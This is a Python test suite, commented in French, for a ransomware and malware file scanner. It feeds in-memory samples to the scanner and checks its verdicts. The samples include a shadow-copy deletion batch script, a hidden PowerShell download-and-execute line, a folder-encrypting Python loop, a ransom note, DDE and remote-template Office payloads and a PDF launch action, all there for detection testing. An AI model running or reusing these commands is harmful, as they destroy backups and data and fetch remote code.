#!/usr/bin/env python3
"""
Tests du moteur multi-formats (filescan.py + scanner.py), avec le vrai modèle.

    python test_filescan.py

Tous les échantillons sont fabriqués en mémoire et sont inoffensifs (chaînes de texte, en-têtes, archives).
Les tests qui ont besoin de vrais exécutables Windows cherchent les lanceurs de pip/setuptools ; vous pouvez
les fournir avec TEST_BENIGN_PE / TEST_SUSPECT_PE (comme test_app.py). Sans exécutables, ces tests sont ignorés.
"""
import bz2
import glob
import gzip
import io
import lzma
import os
import tarfile
import tempfile
import time
import zipfile
from base64 import encodebytes
from pathlib import Path

import joblib

import filescan
import scanner

HERE = Path(__file__).resolve().parent
BUNDLE = joblib.load(HERE / "pe_ransomware_detector.joblib")
SCORER = scanner.make_pe_scorer(BUNDLE)
fails = []


def check(label, cond, extra=""):
    print(("OK   " if cond else "ECHEC"), label, "" if cond else f"  -> {extra}")
    if not cond:
        fails.append(label)


def run(data, name, limits=None, allow=None):
    """Analyse un contenu comme le ferait scanner.scan_one ; retourne l'enregistrement du rapport."""
    with tempfile.TemporaryDirectory() as d:
        p = Path(d) / "upload.bin"
        p.write_bytes(data)
        return scanner.scan_one(p, SCORER, limits, name, allow)


def ids(rec):
    return {f["id"] for f in rec["findings"]}


# ---------------------------------------------------------------- fixtures
def find_pe_fixtures():
    benign = suspect = None
    if os.environ.get("TEST_BENIGN_PE") and os.environ.get("TEST_SUSPECT_PE"):
        return Path(os.environ["TEST_BENIGN_PE"]).read_bytes(), Path(os.environ["TEST_SUSPECT_PE"]).read_bytes()
    try:
        import pip._vendor.distlib as dl
        cands = sorted(glob.glob(os.path.join(os.path.dirname(dl.__file__), "*.exe")))
    except ImportError:
        cands = []
    thr = BUNDLE["threshold"]
    for c in cands:
        data = Path(c).read_bytes()
        s = SCORER(data)[0]
        if s >= thr and suspect is None:
            suspect = data
        if s < thr * 0.5 and benign is None:
            benign = data
    return benign, suspect


BENIGN_PE, SUSPECT_PE = find_pe_fixtures()


def zipb(members):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as z:
        for n, d in members.items():
            z.writestr(n, d)
    return b.getvalue()


def tarb(members):
    b = io.BytesIO()
    with tarfile.open(fileobj=b, mode="w") as t:
        for n, d in members.items():
            ti = tarfile.TarInfo(n)
            ti.size = len(d)
            t.addfile(ti, io.BytesIO(d))
    return b.getvalue()


def pdf_obj(body):
    return b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog " + body + b" >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF"


PNG = b"\x89PNG\r\n\x1a\n" + b"\x00" * 64
NOTE = (b"YOUR FILES HAVE BEEN ENCRYPTED!\nAll your files were encrypted with a unique key. To decrypt your files "
        b"you must pay 0.5 bitcoin to 1BoatSLRHtKNngkdXEeobR76b53LETtpyT within 72 hours or the price will double.\n"
        b"Install Tor Browser and visit abcdefghijklmnop.onion . Your personal ID: 8F2A. Do not rename files.")
BAT = b"@echo off\r\nvssadmin delete shadows /all /quiet\r\nbcdedit /set {default} recoveryenabled no\r\nnet stop veeam\r\n"
RANDOM = os.urandom(20000)
OLE_MAGIC = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1"
OOXML = {"[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w:document/>"}

# ---------------------------------------------------------------- 1. fichiers ordinaires : pas de fausse alerte
for name, data in {"notes.txt": "Bonjour, réunion à 10h. Pensez à sauvegarder vos fichiers.\n".encode(),
                   "table.csv": b"a,b,c\n1,2,3\n", "photo.png": PNG, "page.html": b"<html><body>Salut</body></html>",
                   "ok.docx": zipb(OOXML), "ok.zip": zipb({"a.txt": b"hi", "d/b.txt": b"yo"}),
                   "hello.py": b"print('hello')\n", "run.sh": b"#!/bin/sh\necho hello\n",
                   "ok.pdf": pdf_obj(b"/Pages 2 0 R")}.items():
    r = run(data, name)
    check(f"fichier ordinaire {name} : bénin", r["verdict"] == scanner.VERDICT_OK, r["detail"])
check("article de sécurité (texte long, mots-clés rançongiciel) : pas SUSPECT",
      run(b"Ransomware guide. Never pay bitcoin. Tor browser, decryption key, backups. " * 2000,
          "guide.txt")["verdict"] != scanner.VERDICT_SUSPECT)

# ---------------------------------------------------------------- 2. PDF
r = run(pdf_obj(b"/OpenAction << /S /JavaScript /JS (app.alert(1);) >>"), "a.pdf")
check("PDF avec JavaScript : A_EXAMINER", r["verdict"] == scanner.VERDICT_REVIEW and "pdf-js" in ids(r), ids(r))
r = run(pdf_obj(b"/OpenAction << /S /Launch /F (cmd.exe) >>"), "b.pdf")
check("PDF avec /Launch : SUSPECT", r["verdict"] == scanner.VERDICT_SUSPECT and "pdf-launch" in ids(r))
r = run(pdf_obj(b"/OpenAction << /S /#4Aava#53cript /JS (eval(unescape('x'))) >>"), "c.pdf")
check("PDF aux noms obfusqués (#xx) : détecté malgré l'obfuscation", "pdf-js" in ids(r) and "pdf-obf-names" in ids(r), ids(r))
r = run(b"JUNK" * 10 + pdf_obj(b"/Pages 2 0 R"), "d.pdf")
check("PDF avec octets avant l'en-tête signalé", "pdf-junk-header" in ids(r))
try:
    from pypdf import PdfWriter

    def pdf_with(attach=None, js=None):
        w = PdfWriter()
        w.add_blank_page(100, 100)
        if attach:
            w.add_attachment(*attach)
        if js:
            w.add_js(js)
        b = io.BytesIO()
        w.write(b)
        return b.getvalue()
    r = run(pdf_with(attach=("n.txt", b"hello")), "e.pdf")
    check("PDF avec pièce jointe anodine : bénin", r["verdict"] == scanner.VERDICT_OK and "pdf-embedded" in ids(r) or r["risk"] < 30)
    r = run(pdf_with(js="this.exportDataObject({cName:'x',nLaunch:2});"), "f.pdf")
    check("PDF (créé par pypdf) avec JS, flux compressés : détecté", "pdf-js" in ids(r), ids(r))
    if SUSPECT_PE:
        r = run(pdf_with(attach=("setup.exe", SUSPECT_PE)), "g.pdf")
        check("PDF contenant un PE suspect (fichier embarqué) : SUSPECT", r["verdict"] == scanner.VERDICT_SUSPECT, r["detail"])
except ImportError:
    print("SKIP tests PDF créés avec pypdf (pip install pypdf pour les lancer)")

# ---------------------------------------------------------------- 3. archives
if SUSPECT_PE and BENIGN_PE:
    r = run(zipb({"a.txt": b"x", "b.exe": BENIGN_PE}), "ok2.zip")
    check("zip avec un PE bénin : bénin", r["verdict"] == scanner.VERDICT_OK, r["detail"])
    r = run(zipb({"readme.txt": b"x", "sub/setup.exe": SUSPECT_PE}), "x.zip")
    check("zip avec un PE suspect : SUSPECT, chemin du membre indiqué",
          r["verdict"] == scanner.VERDICT_SUSPECT and any("sub/setup.exe" in f["where"] for f in r["findings"]), r["detail"])
    r = run(zipb({"a.zip": zipb({"b.zip": zipb({"c.exe": SUSPECT_PE})})}), "nest.zip")
    check("zip imbriqué sur 3 niveaux : PE suspect trouvé", r["verdict"] == scanner.VERDICT_SUSPECT)
    r = run(zipb({"1.zip": zipb({"2.zip": zipb({"3.zip": zipb({"c.exe": SUSPECT_PE})})})}), "deep.zip")
    check("imbrication trop profonde : jamais « bénin » (A_EXAMINER)", r["verdict"] == scanner.VERDICT_REVIEW and "too-deep" in ids(r))
    for label, blob, nm in (("gzip", gzip.compress(SUSPECT_PE), "x.gz"), ("bzip2", bz2.compress(SUSPECT_PE), "x.bz2"),
                            ("xz", lzma.compress(SUSPECT_PE), "x.xz"),
                            ("tar.gz", gzip.compress(tarb({"dir/p.exe": SUSPECT_PE})), "x.tar.gz")):
        check(f"{label} contenant un PE suspect : SUSPECT", run(blob, nm)["verdict"] == scanner.VERDICT_SUSPECT)
    mail = (b"From: a@b.c\r\nTo: d@e.f\r\nSubject: facture\r\nMIME-Version: 1.0\r\n"
            b"Content-Type: multipart/mixed; boundary=XX\r\n\r\n--XX\r\nContent-Type: text/plain\r\n\r\nvoir PJ\r\n--XX\r\n"
            b'Content-Type: application/octet-stream; name="facture.pdf.exe"\r\nContent-Transfer-Encoding: base64\r\n'
            b'Content-Disposition: attachment; filename="facture.pdf.exe"\r\n\r\n' + encodebytes(SUSPECT_PE) + b"\r\n--XX--\r\n")
    check("e-mail .eml avec pièce jointe PE suspecte : SUSPECT", run(mail, "m.eml")["verdict"] == scanner.VERDICT_SUSPECT)
    r = run(b"MZ" + b"\x00" * 100 + RANDOM[:50], "pe-camoufle.pdf")
    check("exécutable déguisé en .pdf : signalé (disguised-exec)", "disguised-exec" in ids(r), ids(r))
    r = run(PNG[:16] + os.urandom(30) + SUSPECT_PE, "image.png")
    check("PE caché dans une image : trouvé et noté par le modèle", r["verdict"] == scanner.VERDICT_SUSPECT and "hidden-pe" in ids(r), ids(r))
    r = run(BENIGN_PE, "facture.pdf.exe")
    check("double extension « facture.pdf.exe » : A_EXAMINER", r["verdict"] == scanner.VERDICT_REVIEW and "double-ext" in ids(r))
else:
    print("SKIP tests d'archives avec exécutables : aucun PE de test disponible (voir TEST_BENIGN_PE / TEST_SUSPECT_PE)")

r = run(zipb({"../../evil.txt": b"x"}), "slip.zip")
check("zip avec chemin « ../ » (Zip Slip) signalé", "zip-traversal" in ids(r))
good = bytearray(zipb({"secret.txt": b"contenu"}))
cd = good.index(b"PK\x01\x02")
good[cd + 8] |= 0x01                       # bit 0 des « flags » : membre chiffré
r = run(bytes(good), "protege.zip")
check("zip protégé par mot de passe : A_EXAMINER (contenu non inspectable)",
      r["verdict"] == scanner.VERDICT_REVIEW and "zip-encrypted" in ids(r), ids(r))
r = run(b"PK\x03\x04" + os.urandom(100), "casse.zip")
check("zip corrompu : A_EXAMINER, pas d'erreur", r["verdict"] == scanner.VERDICT_REVIEW and "archive-unreadable" in ids(r))
for name, blob in (("a.7z", b"7z\xbc\xaf\x27\x1c" + b"\0" * 50), ("a.rar", b"Rar!\x1a\x07\x00" + b"\0" * 50),
                   ("a.iso", b"\0" * 0x8001 + b"CD001" + b"\0" * 50)):
    check(f"conteneur non pris en charge {name} : A_EXAMINER (jamais « bénin » par défaut)",
          run(blob, name)["verdict"] == scanner.VERDICT_REVIEW)

# garde-fous anti-bombe : petits plafonds pour que le test soit rapide
small = filescan.Limits(max_member_bytes=8 << 20, max_total_bytes=20 << 20)
t0 = time.time()
r = run(zipb({f"z{i}.bin": b"\0" * (30 << 20) for i in range(6)}), "bombe.zip", small)
check("bombe de décompression : arrêt propre et signalement (limits)", "limits" in ids(r) and r["verdict"] == scanner.VERDICT_REVIEW, ids(r))
check("bombe : analyse rapide (< 10 s)", time.time() - t0 < 10, f"{time.time() - t0:.1f}s")
r = run(zipb({f"f{i}.txt": b"x" for i in range(50)}), "beaucoup.zip", filescan.Limits(max_members=10))
check("trop de fichiers : signalé, pas « bénin »", "limits" in ids(r) and r["verdict"] == scanner.VERDICT_REVIEW)
r = run(zipb({"a.txt": b"x"}), "t.zip", filescan.Limits(max_seconds=0))
check("budget de temps épuisé : A_EXAMINER (fail-safe)", "timeout" in ids(r) and r["verdict"] == scanner.VERDICT_REVIEW, ids(r))

# ---------------------------------------------------------------- 4. Office
r = run(zipb({**OOXML, "word/vbaProject.bin": OLE_MAGIC + "_VBA_PROJECT".encode("utf-16le")}), "m.docm")
check("docx/docm avec macros VBA : A_EXAMINER", r["verdict"] == scanner.VERDICT_REVIEW and "office-macro" in ids(r))
r = run(zipb({**OOXML, "word/document.xml": b'<w:instrText> DDEAUTO "cmd.exe" "/k calc" </w:instrText>'}), "dde.docx")
check("Word avec champ DDE : A_EXAMINER", "office-dde" in ids(r))
r = run(zipb({**OOXML, "word/_rels/settings.xml.rels":
              b'<Relationship Type="x/attachedTemplate" Target="http://evil/t.dotm" TargetMode="External"/>'}), "tpl.docx")
check("Word avec modèle distant : A_EXAMINER", "office-template" in ids(r))
r = run(OLE_MAGIC + b"\0" * 300 + "_VBA_PROJECT".encode("utf-16le"), "old.doc")
check("ancien .doc (OLE) avec macros : A_EXAMINER", r["verdict"] == scanner.VERDICT_REVIEW and "ole-macro" in ids(r))
check("RTF avec objet OLE : A_EXAMINER", run(b"{\\rtf1{\\object{\\*\\objdata 0105}}}", "x.rtf")["verdict"] == scanner.VERDICT_REVIEW)

# ---------------------------------------------------------------- 5. scripts et notes de rançon
r = run(BAT, "clean.bat")
check("script : suppression des copies fantômes + bcdedit : SUSPECT", r["verdict"] == scanner.VERDICT_SUSPECT, ids(r))
check("une seule commande « vssadmin delete shadows » : A_EXAMINER seulement",
      run(b"vssadmin delete shadows /all /quiet\r\n", "a.bat")["verdict"] == scanner.VERDICT_REVIEW)
r = run(b"powershell -nop -w hidden -enc " + b"A" * 120 + b"\r\nIEX (New-Object Net.WebClient).DownloadString('http://x')", "p.ps1")
check("PowerShell encodé + téléchargement + masqué : SUSPECT", r["verdict"] == scanner.VERDICT_SUSPECT, ids(r))
crypt = (b"import os\nfrom cryptography.fernet import Fernet\nf = Fernet(Fernet.generate_key())\n"
         b"for r, d, fs in os.walk('/data'):\n  for n in fs:\n    p = os.path.join(r, n)\n"
         b"    open(p + '.x', 'wb').write(f.encrypt(open(p, 'rb').read()))\n    os.rename(p + '.x', p)\n")
r = run(crypt, "enc.py")
check("script Python qui chiffre tous les fichiers d'un dossier : A_EXAMINER", "file-crypt-loop" in ids(r) and r["verdict"] == scanner.VERDICT_REVIEW, ids(r))
r = run(NOTE, "readme.txt")
check("note de rançon (.txt) : SUSPECT", r["verdict"] == scanner.VERDICT_SUSPECT and "ransom-note" in ids(r), ids(r))
r = run(NOTE.decode().encode("utf-16"), "note.txt")
check("note de rançon encodée en UTF-16 : SUSPECT aussi", r["verdict"] == scanner.VERDICT_SUSPECT, ids(r))
check("note de rançon dans un zip : SUSPECT", run(zipb({"HOW_TO_DECRYPT.txt": NOTE}), "n.zip")["verdict"] == scanner.VERDICT_SUSPECT)
check("fichier dont le NOM est celui d'une note de rançon : signalé",
      "ransom-note-name" in ids(run(b"salut", "HOW_TO_DECRYPT_FILES.txt")))

# ---------------------------------------------------------------- 6. fichiers chiffrés / divers
r = run(RANDOM, "rapport.pdf")
check("« .pdf » rempli d'octets aléatoires (victime de chiffrement) : A_EXAMINER", "encrypted-victim" in ids(r) and r["verdict"] == scanner.VERDICT_REVIEW)
check("photo.jpg aléatoire : A_EXAMINER", "encrypted-victim" in ids(run(RANDOM, "photo.jpg")))
check("extension de ransomware connue (.locky) : A_EXAMINER", "ransom-ext" in ids(run(RANDOM, "budget.xlsx.locky")))
check("blob binaire inconnu sans extension trompeuse : pas d'alerte (pas de faux positif)", run(RANDOM[:1000], "data.bin")["verdict"] == scanner.VERDICT_OK)
check("« .gz » en flux zlib brut (ancien joblib) : pas d'alerte", run(__import__("zlib").compress(RANDOM), "legacy.gz")["verdict"] == scanner.VERDICT_OK)
r = run(b"\x4c\x00\x00\x00\x01\x14\x02\x00" + b"\0" * 40 + "cmd.exe /c powershell".encode("utf-16le"), "x.lnk")
check("raccourci .lnk qui lance powershell : SUSPECT", r["verdict"] == scanner.VERDICT_SUSPECT, ids(r))
check("ELF : A_EXAMINER (non évalué par le modèle)", run(b"\x7fELF" + b"\0" * 60, "prog")["verdict"] == scanner.VERDICT_REVIEW)
check("PE tronqué : NON_ANALYSABLE (comportement d'origine conservé)", run(b"MZ\x90\x00tronque", "x.exe")["verdict"] == scanner.VERDICT_SKIP)
check("fichier vide : NON_ANALYSABLE", run(b"", "vide.txt")["verdict"] == scanner.VERDICT_SKIP)

# ---------------------------------------------------------------- 7. liste blanche
if SUSPECT_PE:
    import hashlib
    h = hashlib.sha256(SUSPECT_PE).hexdigest()
    check("PE suspect connu mais PAS en liste blanche : SUSPECT", run(SUSPECT_PE, "a.exe")["verdict"] == scanner.VERDICT_SUSPECT)
    check("même PE en liste blanche SHA-256 : bénin", run(SUSPECT_PE, "a.exe", allow=frozenset({h}))["verdict"] == scanner.VERDICT_OK)
    check("liste blanche valable aussi pour un membre d'archive", run(zipb({"a.exe": SUSPECT_PE}), "z.zip", allow=frozenset({h}))["verdict"] == scanner.VERDICT_OK)
    with tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False) as f:
        f.write(f"# faux positifs validés\n{h}  # lanceur distlib\nnimportequoi\n")
    check("lecture du fichier de liste blanche", scanner.load_allowlist(f.name) == frozenset({h}))
    os.unlink(f.name)

# ---------------------------------------------------------------- 8. robustesse : jamais d'exception, jamais de fichier laissé
junk = [os.urandom(n) for n in (1, 2, 10, 100, 5000)] + [b"%PDF-" + os.urandom(3000), b"PK\x03\x04" + b"\xff" * 500,
                                                      b"\x1f\x8b" + os.urandom(100), b"BZh9" + os.urandom(100),
                                                      b"\xfd7zXZ\x00" + os.urandom(100), b"MZ" + b"\0" * 62 + os.urandom(300),
                                                      b"{\\rtf" + os.urandom(100), OLE_MAGIC + os.urandom(1000),
                                                      b"ustar".rjust(262, b"\0") + os.urandom(600)]
ok = True
for i, blob in enumerate(junk):
    try:
        run(blob, f"junk{i}.bin")
    except Exception as e:  # noqa: BLE001
        ok = False
        print("   exception sur échantillon", i, repr(e))
check("données corrompues/hostiles : aucune exception", ok)
check("aucun dossier temporaire résiduel", not glob.glob(os.path.join(tempfile.gettempdir(), "scan_*")))

print()
if fails:
    print(f"{len(fails)} test(s) en échec : {fails}")
    raise SystemExit(1)
print("Tous les tests passent.")
